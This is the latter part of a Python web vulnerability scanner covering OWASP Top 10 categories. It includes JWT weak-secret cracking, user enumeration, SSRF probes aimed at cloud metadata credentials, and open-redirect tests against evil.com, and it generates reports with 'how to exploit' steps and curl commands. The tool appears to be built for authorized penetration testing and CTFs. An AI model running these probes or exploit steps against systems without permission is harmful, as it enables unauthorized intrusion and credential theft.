                                    "5. Re-encode without signature\n6. Use forged token"))

                if alg.startswith("hs"):
                    weak = ["secret", "password", "123456", "key", "jwt",
                            "token", "qwerty", "letmein", "changeme", "admin"]
                    import hmac as _hmac, hashlib as _hl
                    msg = f"{parts[0]}.{parts[1]}".encode()
                    for s in weak:
                        bits = 256 if "256" in alg else 384 if "384" in alg else 512
                        h = _hl.sha256 if bits == 256 else _hl.sha384 if bits == 384 else _hl.sha512
                        exp = base64.urlsafe_b64encode(
                            _hmac.new(s.encode(), msg, h).digest()).rstrip(b"=")
                        if exp.decode() == parts[2]:
                            self.add(owasp_code="A07", category="Auth Failures",
                                     severity="CRITICAL", cwe="CWE-321",
                                     title=f"JWT Weak Secret Cracked: '{s}'",
                                     description="JWT signed with guessable secret.",
                                     url=self.target,
                                     remediation="Use cryptographically random 256-bit secret.",
                                     steps=(f"1. Secret is: {s}\n2. Sign new payload with this secret\n"
                                            f"3. Forge admin token\n4. Use at {self.target}"))
                            break
            except Exception:
                pass

    def _session_quality(self):
        P.info("Analysing session token entropy …")
        r = self.base_resp()
        if not r:
            return
        for c in r.cookies:
            if any(kw in c.name.lower() for kw in ["sess", "token", "auth", "sid"]):
                if len(c.value) < 16:
                    self.add(owasp_code="A07", category="Auth Failures",
                             severity="HIGH", cwe="CWE-330",
                             title=f"Short Session ID '{c.name}' ({len(c.value)} chars)",
                             description="Low entropy session — guessable.",
                             url=self.target,
                             remediation="Use ≥128-bit cryptographically random session IDs.")
                if c.value.isdigit():
                    self.add(owasp_code="A07", category="Auth Failures",
                             severity="HIGH", cwe="CWE-330",
                             title=f"Numeric-Only Session ID: '{c.name}'",
                             description="Session is digits-only — likely sequential.",
                             url=self.target,
                             remediation="Use cryptographically random session IDs.")

    def _user_enumeration(self):
        P.info("Testing user enumeration via login …")
        for path in ["/login", "/signin"]:
            url = self.url(path)
            rv = self.http.post(url, data={"username": "admin",
                                             "password": "WRONG_XYZ_PASS_12345"})
            ri = self.http.post(url, data={"username": "noexist_xyz_abc123",
                                             "password": "WRONG_XYZ_PASS_12345"})
            if rv and ri:
                diff = abs(len(rv.text) - len(ri.text))
                if diff > 15 or rv.status_code != ri.status_code:
                    self.add(owasp_code="A07", category="Auth Failures",
                             severity="MEDIUM", cwe="CWE-203",
                             title="Username Enumeration via Login",
                             description="Different responses for valid vs invalid usernames.",
                             url=url,
                             evidence=f"Valid user: {len(rv.text)}B | Invalid: {len(ri.text)}B",
                             remediation="Return identical error messages for all credential failures.",
                             steps=("1. POST to login with 'admin' + wrong password\n"
                                    "2. POST with random username + wrong password\n"
                                    "3. Compare response size/content to find valid usernames\n"
                                    "4. Use ffuf to enumerate: ffuf -w usernames.txt -X POST "
                                    f"-d 'username=FUZZ&password=x' -u {url}"))
                    break

    def _session_fixation(self):
        P.info("Testing session fixation …")
        pre = self.http.get(self.target)
        if not pre:
            return
        pre_cookies = {c.name: c.value for c in pre.cookies}
        for path in ["/login", "/signin"]:
            r = self.http.post(self.url(path),
                                data={"username": "test", "password": "test"})
            if r:
                post_cookies = {c.name: c.value for c in r.cookies}
                for name in pre_cookies:
                    if name in post_cookies and pre_cookies[name] == post_cookies[name]:
                        self.add(owasp_code="A07", category="Auth Failures",
                                 severity="HIGH", cwe="CWE-384",
                                 title=f"Session Fixation — '{name}' Not Rotated Post-Login",
                                 description="Session ID unchanged after authentication.",
                                 url=self.url(path),
                                 remediation="Regenerate session ID on every successful login.",
                                 steps=("1. Get session cookie before login\n"
                                        "2. Login with any credentials\n"
                                        "3. Session cookie unchanged → fixation possible"))
                break


# ═══════════════════════════════════════════════════════════════════════
#  A08 — SOFTWARE INTEGRITY FAILURES
# ═══════════════════════════════════════════════════════════════════════

class A08(BaseModule):
    def run(self):
        P.section("A08", "Software & Data Integrity Failures")
        self._sri_check()
        self._insecure_resources()
        self._deser_probe()

    def _sri_check(self):
        P.info("Checking Subresource Integrity (SRI) on external scripts …")
        
        r = self.base_resp()
        if not r:
            return

        soup = BeautifulSoup(r.text, "html.parser")

        # Only check script and link tags for SRI
        for tag in soup.find_all(["script", "link"]):
            src = tag.get("src") or tag.get("href")

            if src and not src.startswith(("/", "data:")):
                if not tag.get("integrity"):
                    self.add(
                        owasp_code="A08",
                        category="Integrity Failures",
                        severity="LOW",
                        cwe="CWE-353",
                        title="Missing SRI on External Resource",
                        description=f"External resource loaded without integrity check: {src[:80]}",
                        url=self.target,
                        remediation="Add integrity and crossorigin attributes to external tags."
                    )
    def _insecure_resources(self):
        P.info("Checking for HTTP resources on HTTPS page …")
        r = self.base_resp()
        if not r:
            return
        http_srcs = re.findall(r'src=["\']?(http://[^"\'>\s]+)', r.text)
        for src in http_srcs[:5]:
            self.add(owasp_code="A08", category="Integrity Failures",
                     severity="MEDIUM", cwe="CWE-319",
                     title="Mixed Content — HTTP Resource on HTTPS Page",
                     description=f"Insecure resource: {src[:100]}",
                     url=self.target,
                     remediation="Load all resources over HTTPS.")

    def _deser_probe(self):
        P.info("Probing for unsafe deserialization …")
        paths = ["/upload", "/api/data", "/api/import", "/api/v1/data"]
        java_magic = b"\xac\xed\x00\x05"
        php_payload = b'O:8:"stdClass":0:{}'
        for path in paths:
            for payload in [java_magic, php_payload]:
                r = self.http.session.post(
                    self.url(path), data=payload,
                    headers={"Content-Type": "application/octet-stream"},
                    timeout=5, verify=False)
                if r and any(kw in r.text for kw in
                              ["ClassNotFoundException", "unserialize",
                               "ObjectInputStream", "java.io"]):
                    self.add(owasp_code="A08", category="Integrity Failures",
                             severity="HIGH", cwe="CWE-502",
                             title="Unsafe Deserialization Detected",
                             description="Endpoint processes serialized objects and leaks errors.",
                             url=self.url(path),
                             remediation="Use JSON. Implement deserialization allowlists/filters.")
                    break


# ═══════════════════════════════════════════════════════════════════════
#  A09 — LOGGING FAILURES
# ═══════════════════════════════════════════════════════════════════════

class A09(BaseModule):
    def run(self):
        P.section("A09", "Security Logging & Monitoring Failures")
        self._stack_traces()
        self._log_files()

    def _stack_traces(self):
        P.info("Triggering errors to check for debug output …")
        triggers = ["/?id=INVALID", "/nonexistent_xyz_12345",
                    "/?__debug__=1", "/?q='", "/?x[]=1&x[]=2"]
        stack_pats = [
            r'Traceback \(most recent call last\)',
            r'at .+\(.+\.java:\d+\)',
            r'System\.Exception',
            r'Stack trace:', r'in .+\.php on line \d+',
            r'Fatal error:', r'Warning:.*on line',
            r'mysqli_connect\(', r'pg_connect\(',
            r'NullPointerException', r'UndefinedError',
        ]
        for suffix in triggers:
            r = self.http.get(self.target + suffix, timeout=6)
            if not r:
                continue
            for pat in stack_pats:
                if re.search(pat, r.text, re.IGNORECASE):
                    self.add(owasp_code="A09", category="Logging Failures",
                             severity="MEDIUM", cwe="CWE-209",
                             title="Stack Trace / Debug Info in Error Response",
                             description="Application leaks internal details in error pages.",
                             url=self.target + suffix,
                             evidence=re.search(pat, r.text, re.I).group(0)[:200],
                             remediation="Log errors server-side. Show generic messages to users.",
                             curl_cmd=f"curl '{self.target + suffix}'")
                    return

    def _log_files(self):
        P.info("Checking for exposed log files …")
        log_paths = ["/error.log", "/debug.log", "/application.log",
                     "/logs/error.log", "/logs/access.log",
                     "/storage/logs/laravel.log", "/app.log",
                     "/access.log", "/server.log"]
        for path in log_paths:
            r = self.http.get(self.url(path), timeout=5)
            if r and r.status_code == 200 and len(r.text) > 50:
                if any(kw in r.text.lower()
                       for kw in ["error", "warning", "exception", "get /"]):
                    self.add(owasp_code="A09", category="Logging Failures",
                             severity="HIGH", cwe="CWE-532",
                             title=f"Log File Exposed: {path}",
                             description="Application log accessible publicly.",
                             url=self.url(path), evidence=r.text[:200],
                             remediation="Move logs outside webroot. Block via webserver config.",
                             curl_cmd=f"curl {self.url(path)}")


# ═══════════════════════════════════════════════════════════════════════
#  A10 — SSRF
# ═══════════════════════════════════════════════════════════════════════

class A10(BaseModule):
    SSRF_INDICATORS = [
        "ami-", "instance-id", "local-ipv4",  # AWS metadata
        "root:", "/bin/", "uid=",              # file://
        "127.0.0.1", "localhost", "::1",
        "stats\r\n", "+PONG",                  # Redis/Memcached
    ]

    def run(self):
        P.section("A10", "Server-Side Request Forgery (SSRF)")
        self._url_params()
        self._open_redirect()
        self._webhook_endpoints()

    def _url_params(self):
        P.info("Testing SSRF in URL-type parameters …")
        tested = set()
        for ep in self.endpoints[:50]:
            all_p = list(ep.params.keys()) + list(ep.form_data.keys())
            for p in all_p:
                if p.lower() not in SSRF_PARAM_NAMES:
                    continue
                key = (ep.url.split("?")[0], p)
                if key in tested:
                    continue
                tested.add(key)
                for payload in SSRF_PAYLOADS[:8]:
                    resp = self._do(ep, p, payload)
                    if resp:
                        ind = Differ.keyword_appears(resp, self.SSRF_INDICATORS)
                        if ind:
                            self.add(
                                owasp_code="A10", category="SSRF",
                                severity="CRITICAL", cwe="CWE-918",
                                title=f"SSRF — Parameter '{p}'",
                                description="Server fetched internal resource via user-controlled URL.",
                                url=ep.url, parameter=p, payload=payload,
                                evidence=resp.text[:300],
                                remediation="Allowlist URLs. Block internal IP ranges. Use DNS rebinding protection.",
                                curl_cmd=self._curl_ep(ep, p, payload),
                                steps=(f"1. Find '{p}' parameter at {ep.url}\n"
                                       f"2. Set to: {payload}\n3. Response contains internal data\n"
                                       f"4. For AWS CTF: try http://169.254.169.254/latest/meta-data/iam/security-credentials/"),
                            )
                            return

        # Direct probe on common param names
        for p in SSRF_PARAM_NAMES[:12]:
            for payload in SSRF_PAYLOADS[:6]:
                r = self.http.get(self.target, params={p: payload})
                if r:
                    ind = Differ.keyword_appears(r, self.SSRF_INDICATORS)
                    if ind:
                        self.add(
                            owasp_code="A10", category="SSRF",
                            severity="CRITICAL", cwe="CWE-918",
                            title=f"SSRF via Direct Parameter '{p}'",
                            description="Root URL parameter enables SSRF.",
                            url=self.target, parameter=p, payload=payload,
                            evidence=r.text[:300],
                            remediation="Validate and allowlist all URL inputs.",
                            curl_cmd=f"curl '{self.target}?{p}={urllib.parse.quote(payload)}'",
                        )
                        return

    def _open_redirect(self):
        P.info("Testing open redirect …")
        redirect_params = ["redirect", "return", "next", "dest",
                            "goto", "url", "continue", "returnUrl", "r"]
        evil = "https://evil.com"
        for p in redirect_params:
            for payload in [evil, f"//{evil[8:]}", f"/\\{evil[8:]}"]:
                r = self.http.get(self.target, params={p: payload},
                                   allow_redirects=False, timeout=5)
                if r and r.status_code in [301, 302, 303, 307, 308]:
                    loc = r.headers.get("Location", "")
                    if "evil.com" in loc:
                        self.add(
                            owasp_code="A10", category="SSRF",
                            severity="MEDIUM", cwe="CWE-601",
                            title=f"Open Redirect — Parameter '{p}'",
                            description="Server redirects to arbitrary external URL.",
                            url=self.target, parameter=p, payload=payload,
                            evidence=f"Location: {loc}",
                            remediation="Validate redirect targets against allowlist.",
                            curl_cmd=f"curl -I '{self.target}?{p}={urllib.parse.quote(payload)}'",
                            steps=(f"1. Access {self.target}?{p}={payload}\n"
                                   f"2. Response redirects to evil.com\n"
                                   f"3. Use for phishing or OAuth token theft"),
                        )
                        return

    def _webhook_endpoints(self):
        P.info("Testing webhook/fetch endpoints for SSRF …")
        paths = ["/webhook", "/api/webhook", "/fetch",
                  "/preview", "/screenshot", "/render", "/api/proxy"]
        for path in paths:
            url = self.url(path)
            for payload in SSRF_PAYLOADS[:4]:
                r = self.http.post(url, json={"url": payload}, timeout=6)
                if r and r.status_code in [200, 201]:
                    ind = Differ.keyword_appears(r, self.SSRF_INDICATORS)
                    if ind:
                        self.add(
                            owasp_code="A10", category="SSRF",
                            severity="CRITICAL", cwe="CWE-918",
                            title=f"SSRF via Webhook: {path}",
                            description="Webhook fetches arbitrary internal URLs.",
                            url=url, payload=payload,
                            evidence=r.text[:200],
                            remediation="Block internal IP ranges in webhook handler.",
                            curl_cmd=(f"curl -X POST '{url}' "
                                      f"-H 'Content-Type: application/json' "
                                      f'-d \'{{"url":"{payload}"}}\' '),
                        )
                        break

    def _curl_ep(self, ep, param, payload):
        if ep.method == "POST":
            d = "&".join(f"{k}={urllib.parse.quote(str(v))}"
                         for k, v in ep.form_data.items())
            d = re.sub(rf'{param}=[^&]*',
                       f'{param}={urllib.parse.quote(payload)}', d)
            return f"curl -X POST '{ep.url}' -d '{d}'"
        return f"curl '{ep.url}?{param}={urllib.parse.quote(payload)}'"


# ═══════════════════════════════════════════════════════════════════════
#  PRETTY TERMINAL REPORT
# ═══════════════════════════════════════════════════════════════════════

def print_pretty_report(findings: List[Finding], target: str, elapsed: float):
    """Prints a clean, readable, actionable terminal report."""
    sev = defaultdict(int)
    for f in findings:
        sev[f.severity] += 1

    print(f"\n\n{Fore.WHITE + Style.BRIGHT}{'═'*72}")
    print(f"  📋  DETAILED FINDINGS REPORT")
    print(f"{'═'*72}{Style.RESET_ALL}")

    sorted_findings = sorted(findings,
                              key=lambda x: -SEVERITY_ORDER.get(x.severity, 0))

    for f in sorted_findings:
        col = SEVERITY_COLORS.get(f.severity, Fore.WHITE)
        print(f"\n  {col}┌─ [{f.severity}] #{f.id} — {f.title}{Style.RESET_ALL}")
        print(f"  │  {Fore.CYAN}OWASP:{Style.RESET_ALL}  {f.owasp_code}  │  "
              f"{Fore.CYAN}CWE:{Style.RESET_ALL} {f.cwe}  │  "
              f"{Fore.CYAN}CVSS:{Style.RESET_ALL} {f.cvss_range}")
        print(f"  │  {Fore.WHITE}URL:{Style.RESET_ALL}     {f.url}")
        if f.parameter:
            print(f"  │  {Fore.WHITE}Param:{Style.RESET_ALL}   {f.parameter}")
        if f.payload:
            print(f"  │  {Fore.GREEN}Payload:{Style.RESET_ALL} {f.payload[:80]}")
        if f.evidence:
            print(f"  │  {Fore.YELLOW}Evidence:{Style.RESET_ALL}{f.evidence[:100]}")
        if f.steps:
            print(f"  │")
            print(f"  │  {Fore.MAGENTA}HOW TO EXPLOIT:{Style.RESET_ALL}")
            for line in f.steps.splitlines():
                print(f"  │    {line}")
        if f.curl_cmd:
            print(f"  │")
            print(f"  │  {Fore.CYAN}REPRODUCE:{Style.RESET_ALL}")
            print(f"  │    {f.curl_cmd[:100]}")
        print(f"  │  {Fore.WHITE}FIX:{Style.RESET_ALL}     {f.remediation[:100]}")
        print(f"  └{'─'*68}")

    # Summary table
    print(f"\n{Fore.WHITE + Style.BRIGHT}{'═'*72}")
    print(f"  SCAN SUMMARY  —  {target}")
    print(f"  Duration: {elapsed:.1f}s  |  Findings: {len(findings)}")
    print(f"{'═'*72}{Style.RESET_ALL}")
    for label, color in [("CRITICAL", Fore.RED + Style.BRIGHT),
                          ("HIGH",     Fore.MAGENTA + Style.BRIGHT),
                          ("MEDIUM",   Fore.YELLOW),
                          ("LOW",      Fore.CYAN),
                          ("INFO",     Fore.WHITE)]:
        count = sev[label]
        bar   = "█" * min(count * 3, 40)
        print(f"  {color}{label:8} {count:3}  {bar}{Style.RESET_ALL}")

    if sev["CRITICAL"]:
        print(f"\n  {Fore.RED + Style.BRIGHT}🚨  CRITICAL issues — exploit path exists. Act immediately.{Style.RESET_ALL}")
    elif sev["HIGH"]:
        print(f"\n  {Fore.MAGENTA + Style.BRIGHT}⚠   HIGH severity findings. Manual verification recommended.{Style.RESET_ALL}")
    elif not findings:
        print(f"\n  {Fore.GREEN + Style.BRIGHT}✓   No vulnerabilities detected. Try manual testing.{Style.RESET_ALL}")

    print(f"\n{'─'*72}\n")


# ═══════════════════════════════════════════════════════════════════════
#  HTML REPORT
# ═══════════════════════════════════════════════════════════════════════

def generate_html(target, findings, elapsed, outfile):
    sev_counts = defaultdict(int)
    for f in findings:
        sev_counts[f.severity] += 1

    risk = ("CRITICAL" if sev_counts["CRITICAL"] else
            "HIGH"     if sev_counts["HIGH"]     else
            "MEDIUM"   if sev_counts["MEDIUM"]   else
            "LOW"      if sev_counts["LOW"]       else "CLEAN")

    risk_col = {"CRITICAL": "#dc2626", "HIGH": "#9333ea",
                 "MEDIUM": "#f59e0b",  "LOW": "#06b6d4", "CLEAN": "#22c55e"}

    rows = ""
    for f in sorted(findings, key=lambda x: -SEVERITY_ORDER.get(x.severity, 0)):
        col = risk_col.get(f.severity, "#6b7280")
        steps_html = html.escape(f.steps).replace("\n", "<br>") if f.steps else "—"
        curl_html  = html.escape(f.curl_cmd) if f.curl_cmd else "—"
        rows += f"""
        <tr>
          <td><span class="badge" style="background:{col}">{f.severity}</span></td>
          <td><code style="color:#0ea5e9">{f.owasp_code}</code><br>
              <small style="color:#64748b">{html.escape(f.cwe)}</small></td>
          <td><strong>{html.escape(f.title)}</strong><br>
              <small style="color:#94a3b8">{html.escape(f.description)}</small></td>
          <td><code style="color:#f97316;font-size:11px">{html.escape(f.url)}</code>
              {f'<br><small style="color:#94a3b8">Param: {html.escape(f.parameter)}</small>' if f.parameter else ''}</td>
          <td><code style="color:#22c55e;font-size:11px;word-break:break-all">{html.escape(f.payload) if f.payload else "—"}</code></td>
          <td style="font-size:11px;color:#e2e8f0">{html.escape(f.evidence[:200]) if f.evidence else "—"}</td>
          <td style="font-size:11px;color:#a78bfa">{steps_html}</td>
          <td><code style="font-size:10px;color:#38bdf8;word-break:break-all">{curl_html}</code></td>
          <td style="font-size:11px;color:#94a3b8">{html.escape(f.remediation)}</td>
        </tr>"""

    owasp_cards = ""
    for code, name in [("A01","Broken Access Control"),("A02","Cryptographic Failures"),
                        ("A03","Injection"),("A04","Insecure Design"),
                        ("A05","Security Misconfiguration"),("A06","Vulnerable Components"),
                        ("A07","Auth Failures"),("A08","Integrity Failures"),
                        ("A09","Logging Failures"),("A10","SSRF")]:
        cf = [f for f in findings if f.owasp_code == code]
        top_sev = max((f.severity for f in cf), key=lambda s: SEVERITY_ORDER.get(s, 0),
                      default="NONE")
        bc = risk_col.get(top_sev, "#1e293b")
        owasp_cards += f"""
        <div style="background:#0f172a;border-left:4px solid {bc};border-radius:6px;
                    padding:14px;margin-bottom:10px;display:flex;
                    justify-content:space-between;align-items:center">
          <div>
            <strong style="color:#e2e8f0">[{code}] {name}</strong><br>
            <a href="{OWASP_REFS.get(code,'#')}" style="color:#38bdf8;font-size:12px"
               target="_blank">OWASP Reference →</a>
          </div>
          <span class="badge" style="background:{bc}">{len(cf)} finding{'s' if len(cf)!=1 else ''}</span>
        </div>"""

    page = f"""<!DOCTYPE html>
<html lang="en"><head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>OWASP Scan — {html.escape(target)}</title>
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
body{{font-family:'Segoe UI',Arial,sans-serif;background:#0f172a;color:#e2e8f0;line-height:1.6}}
.container{{max-width:1600px;margin:0 auto;padding:24px}}
header{{background:linear-gradient(135deg,#1e3a5f,#0f172a);padding:32px;
        border-radius:12px;margin-bottom:24px;border:1px solid #1e40af}}
h1{{font-size:26px;color:#38bdf8;margin-bottom:6px}}
.meta{{color:#94a3b8;font-size:13px}}
.grid{{display:grid;grid-template-columns:repeat(auto-fit,minmax(140px,1fr));gap:14px;margin-bottom:24px}}
.card{{background:#1e293b;border-radius:8px;padding:18px;text-align:center;border:1px solid #334155}}
.num{{font-size:34px;font-weight:bold;display:block}}
.lbl{{font-size:12px;color:#94a3b8}}
section{{background:#1e293b;border-radius:8px;padding:22px;margin-bottom:22px;border:1px solid #334155}}
h2{{color:#38bdf8;font-size:17px;margin-bottom:14px;padding-bottom:7px;border-bottom:1px solid #334155}}
.badge{{display:inline-block;padding:3px 9px;border-radius:4px;font-size:11px;font-weight:bold;color:#fff}}
table{{width:100%;border-collapse:collapse;font-size:12px}}
th{{background:#0f172a;color:#94a3b8;padding:9px 11px;text-align:left;
    font-weight:600;text-transform:uppercase;font-size:10px}}
td{{padding:11px;border-bottom:1px solid #0f172a;vertical-align:top}}
tr:hover td{{background:#0f172a}}
code{{background:#0f172a;padding:1px 5px;border-radius:3px;font-family:monospace}}
footer{{text-align:center;color:#475569;font-size:11px;margin-top:22px}}
.risk{{display:inline-block;padding:4px 16px;border-radius:4px;
       font-size:13px;font-weight:bold;color:#fff}}
</style></head><body>
<div class="container">
<header>
  <h1>🔍 OWASP Top 10 Deep Scan Report</h1>
  <div class="meta">
    <strong>Target:</strong> {html.escape(target)} &nbsp;|&nbsp;
    <strong>Date:</strong> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} &nbsp;|&nbsp;
    <strong>Duration:</strong> {elapsed:.1f}s &nbsp;|&nbsp;
    <strong>Tool:</strong> OWASP Scan v{VERSION} by Kandeel &nbsp;|&nbsp;
    <strong>Risk:</strong>
    <span class="risk" style="background:{risk_col.get(risk,'#6b7280')}">{risk}</span>
  </div>
</header>
<div class="grid">
  <div class="card"><span class="num">{len(findings)}</span><span class="lbl">Total</span></div>
  <div class="card"><span class="num" style="color:#dc2626">{sev_counts['CRITICAL']}</span><span class="lbl">Critical</span></div>
  <div class="card"><span class="num" style="color:#9333ea">{sev_counts['HIGH']}</span><span class="lbl">High</span></div>
  <div class="card"><span class="num" style="color:#f59e0b">{sev_counts['MEDIUM']}</span><span class="lbl">Medium</span></div>
  <div class="card"><span class="num" style="color:#06b6d4">{sev_counts['LOW']}</span><span class="lbl">Low</span></div>
  <div class="card"><span class="num" style="color:#6b7280">{sev_counts['INFO']}</span><span class="lbl">Info</span></div>
</div>
<section><h2>📊 OWASP Top 10 Coverage</h2>{owasp_cards}</section>
<section>
  <h2>🎯 All Findings — with Exploit Steps & Reproduction Commands</h2>
  <div style="overflow-x:auto">
  <table>
    <thead><tr>
      <th>Sev</th><th>OWASP/CWE</th><th>Title & Description</th>
      <th>URL & Param</th><th>Payload</th><th>Evidence</th>
      <th>Exploit Steps</th><th>cURL Command</th><th>Fix</th>
    </tr></thead>
    <tbody>{rows or '<tr><td colspan="9" style="text-align:center;color:#22c55e;padding:20px">✅ No vulnerabilities found</td></tr>'}</tbody>
  </table></div>
</section>
<footer>OWASP Scan v{VERSION} by Kandeel &nbsp;•&nbsp; {datetime.now().strftime('%Y-%m-%d')} &nbsp;•&nbsp;
Use only against systems you own or have permission to test.</footer>
</div></body></html>"""

    with open(outfile, "w", encoding="utf-8") as fh:
        fh.write(page)
    P.ok(f"HTML report → {outfile}")


def generate_json(target, findings, elapsed, outfile):
    data = {
        "tool": f"OWASP Scan v{VERSION}", "author": "Kandeel",
        "target": target, "date": datetime.now().isoformat(),
        "duration": round(elapsed, 2),
        "summary": {
            "total":    len(findings),
            "critical": sum(1 for f in findings if f.severity == "CRITICAL"),
            "high":     sum(1 for f in findings if f.severity == "HIGH"),
            "medium":   sum(1 for f in findings if f.severity == "MEDIUM"),
            "low":      sum(1 for f in findings if f.severity == "LOW"),
            "info":     sum(1 for f in findings if f.severity == "INFO"),
        },
        "findings": [f.to_dict() for f in findings],
    }
    with open(outfile, "w", encoding="utf-8") as fh:
        json.dump(data, fh, indent=2)
    P.ok(f"JSON report → {outfile}")


# ═══════════════════════════════════════════════════════════════════════
#  MAIN SCANNER
# ═══════════════════════════════════════════════════════════════════════

class Scanner:
    def __init__(self, args):
        self.target   = args.url.rstrip("/")
        self.threads  = args.threads
        self.timeout  = args.timeout
        self.findings = []

        cookies = {}
        if args.cookie:
            for pair in args.cookie.split(";"):
                pair = pair.strip()
                if "=" in pair:
                    k, v = pair.split("=", 1)
                    cookies[k.strip()] = v.strip()

        self.http = HTTP(cookies=cookies, timeout=self.timeout,
                          proxy=getattr(args, "proxy", None))

        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        domain = urllib.parse.urlparse(self.target).netloc.replace(":", "_")
        self.html_out = args.output or f"report_{domain}_{ts}.html"
        self.json_out = self.html_out.replace(".html", ".json")
        self.max_pages = getattr(args, "max_pages", 80)

    def run(self):
        P.banner(self.target, self.threads)

        P.info("Verifying target reachability …")
        resp = self.http.get(self.target)
        if not resp:
            P.err(f"Cannot reach {self.target}")
            sys.exit(1)
        P.ok(f"Reachable — HTTP {resp.status_code} — "
             f"Server: {resp.headers.get('Server', 'unknown')}")

        # Deep crawl
        crawler = DeepCrawler(self.http, self.target,
                               max_pages=self.max_pages, threads=self.threads)
        endpoints = crawler.crawl()
        pages     = crawler.pages

        start = time.time()
        modules = [A01, A02, A03, A04, A05, A06, A07, A08, A09, A10]

        for ModClass in modules:
            try:
                ModClass(self.http, self.target, self.findings,
                         endpoints, pages).run()
            except KeyboardInterrupt:
                P.warn("Interrupted — generating partial report …")
                break
            except Exception as e:
                P.err(f"Module {ModClass.__name__} error: {e}")

        elapsed = time.time() - start

        print_pretty_report(self.findings, self.target, elapsed)
        generate_html(self.target, self.findings, elapsed, self.html_out)
        generate_json(self.target, self.findings, elapsed, self.json_out)


# ═══════════════════════════════════════════════════════════════════════
#  CLI
# ═══════════════════════════════════════════════════════════════════════

def main():
    ap = argparse.ArgumentParser(
        prog="owasp-scan",
        description=f"OWASP Top 10 Deep Scanner v{VERSION}",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 scanner.py -u https://target.com
  python3 scanner.py -u http://target.com -c "session=abc; token=xyz"
  python3 scanner.py -u https://ctf.com -t 20 --timeout 8 -o ctf.html
  python3 scanner.py -u https://target.com --proxy http://127.0.0.1:8080
  python3 scanner.py -u https://target.com --max-pages 150

Legal: Only scan systems you own or have explicit written permission to test.
""")
    ap.add_argument("-u",  "--url",       required=True)
    ap.add_argument("-c",  "--cookie",    default=None,
                    help="Cookies e.g. 'session=abc; token=xyz'")
    ap.add_argument("-t",  "--threads",   type=int, default=10)
    ap.add_argument("-T",  "--timeout",   type=int, default=10)
    ap.add_argument("-o",  "--output",    default=None)
    ap.add_argument("--proxy",            default=None)
    ap.add_argument("--max-pages",        type=int, default=80, dest="max_pages",
                    help="Max pages to crawl (default: 80)")
    args = ap.parse_args()

    if not args.url.startswith(("http://", "https://")):
        print(f"{Fore.RED}[!] URL must start with http:// or https://{Style.RESET_ALL}")
        sys.exit(1)

    Scanner(args).run()


if __name__ == "__main__":
    main()
